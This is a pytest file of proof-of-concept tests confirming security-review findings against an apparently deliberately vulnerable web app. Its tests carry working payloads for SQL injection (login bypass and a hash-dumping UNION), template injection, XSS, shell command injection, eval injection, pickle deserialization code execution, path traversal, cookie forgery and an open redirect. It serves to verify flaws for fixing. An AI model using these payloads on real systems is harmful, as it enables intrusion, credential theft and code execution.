"""
Proof-of-concept tests: each one shows that a finding from the review can
really be exploited in the original application.
"""
import base64
import io
import pickle

from conftest import vuln_register_and_login


def test_sql_injection_login_bypass(vuln_client):
    # F-02: log in as admin without knowing the password
    resp = vuln_client.post("/login", data={"username": "admin' --", "password": "anything"})
    assert resp.status_code == 302
    assert "Welcome, admin" in vuln_client.get("/").get_data(as_text=True)


def test_sql_injection_union_dumps_password_hashes(vuln_client):
    vuln_register_and_login(vuln_client, "alice")
    payload = "zzz' UNION SELECT id, username || ':' || password FROM users --"
    html = vuln_client.get("/search", query_string={"q": payload}).get_data(as_text=True)
    assert "admin:" in html


def test_server_side_template_injection(vuln_client):
    # F-03: Jinja expression is evaluated on the server
    html = vuln_client.get("/search", query_string={"q": "{{ 7 * 7 }}"}).get_data(as_text=True)
    assert "Results for: 49" in html


def test_reflected_xss(vuln_client):
    html = vuln_client.get("/search", query_string={"q": "<script>alert(1)</script>"}).get_data(as_text=True)
    assert "<script>alert(1)</script>" in html


def test_stored_xss_in_note(vuln_client):
    vuln_register_and_login(vuln_client, "alice")
    vuln_client.post("/notes/new", data={"title": "hi", "body": "<img src=x onerror=alert(1)>"})
    html = vuln_client.get("/notes/2").get_data(as_text=True)
    assert "<img src=x onerror=alert(1)>" in html


def test_idor_read_other_users_note(vuln_client):
    # F-10: note 1 belongs to admin, alice can read it
    vuln_register_and_login(vuln_client, "alice")
    html = vuln_client.get("/notes/1").get_data(as_text=True)
    assert "Pr0d-Passw0rd!" in html


def test_command_injection(vuln_client):
    # F-05: ';' ends the ping command and starts a new one
    vuln_register_and_login(vuln_client, "alice")
    html = vuln_client.post("/tools", data={"tool": "ping", "host": "127.0.0.1 -c 0; echo INJECTED_$((6*7))"}
                            ).get_data(as_text=True)
    assert "INJECTED_42" in html


def test_eval_code_injection(vuln_client):
    # F-06
    html = vuln_client.post("/tools", data={"tool": "calc",
                                            "expression": "__import__('os').getcwd()"}).get_data(as_text=True)
    assert "/" in html.split("<pre>")[1]


def test_insecure_deserialization(vuln_client):
    # F-07: a crafted cookie makes the server run code while unpickling
    class Exploit:
        def __reduce__(self):
            return (eval, ("{'theme': 'code-ran-' + str(6 * 7)}",))

    vuln_register_and_login(vuln_client, "alice")
    vuln_client.set_cookie("prefs", base64.b64encode(pickle.dumps(Exploit())).decode())
    assert "code-ran-42" in vuln_client.get("/").get_data(as_text=True)


def test_path_traversal_reads_source_code(vuln_client):
    # F-08
    resp = vuln_client.get("/download", query_string={"name": "/etc/hostname"})
    assert resp.status_code == 200


def test_unrestricted_upload_with_traversal_name(vuln_client, tmp_path):
    # F-14: the client-chosen file name is used as-is
    data = {"file": (io.BytesIO(b"print('owned')"), "evil.py")}
    resp = vuln_client.post("/files", data=data, content_type="multipart/form-data")
    assert resp.status_code == 200
    assert (tmp_path / "uploads" / "evil.py").exists()


def test_admin_cookie_forgery(vuln_client):
    # F-11: anyone can set is_admin=1 and see every password hash
    vuln_client.set_cookie("is_admin", "1")
    html = vuln_client.get("/admin").get_data(as_text=True)
    assert "Password hash" in html and "admin" in html


def test_open_redirect(vuln_client):
    # F-12
    vuln_client.post("/register", data={"username": "bob", "password": "pw"})
    resp = vuln_client.post("/login?next=https://evil.example/phish",
                            data={"username": "bob", "password": "pw"})
    assert resp.headers["Location"] == "https://evil.example/phish"


def test_reset_token_leaked_and_weak(vuln_client):
    # F-13: 6 digit code from random.randint, and it is printed on the page
    html = vuln_client.post("/reset", data={"username": "admin"}).get_data(as_text=True)
    assert "debug:" in html


def test_user_enumeration_message(vuln_client):
    # F-16
    html = vuln_client.post("/login", data={"username": "admin", "password": "nope"}).get_data(as_text=True)
    assert "Invalid password for user admin" in html


def test_stack_trace_disclosure(vuln_client):
    # F-17: a bad note id breaks the SQL query and the full traceback is returned
    resp = vuln_client.get("/notes/abc")
    html = resp.get_data(as_text=True)
    assert resp.status_code == 500
    assert "Traceback" in html and "sqlite3.OperationalError" in html
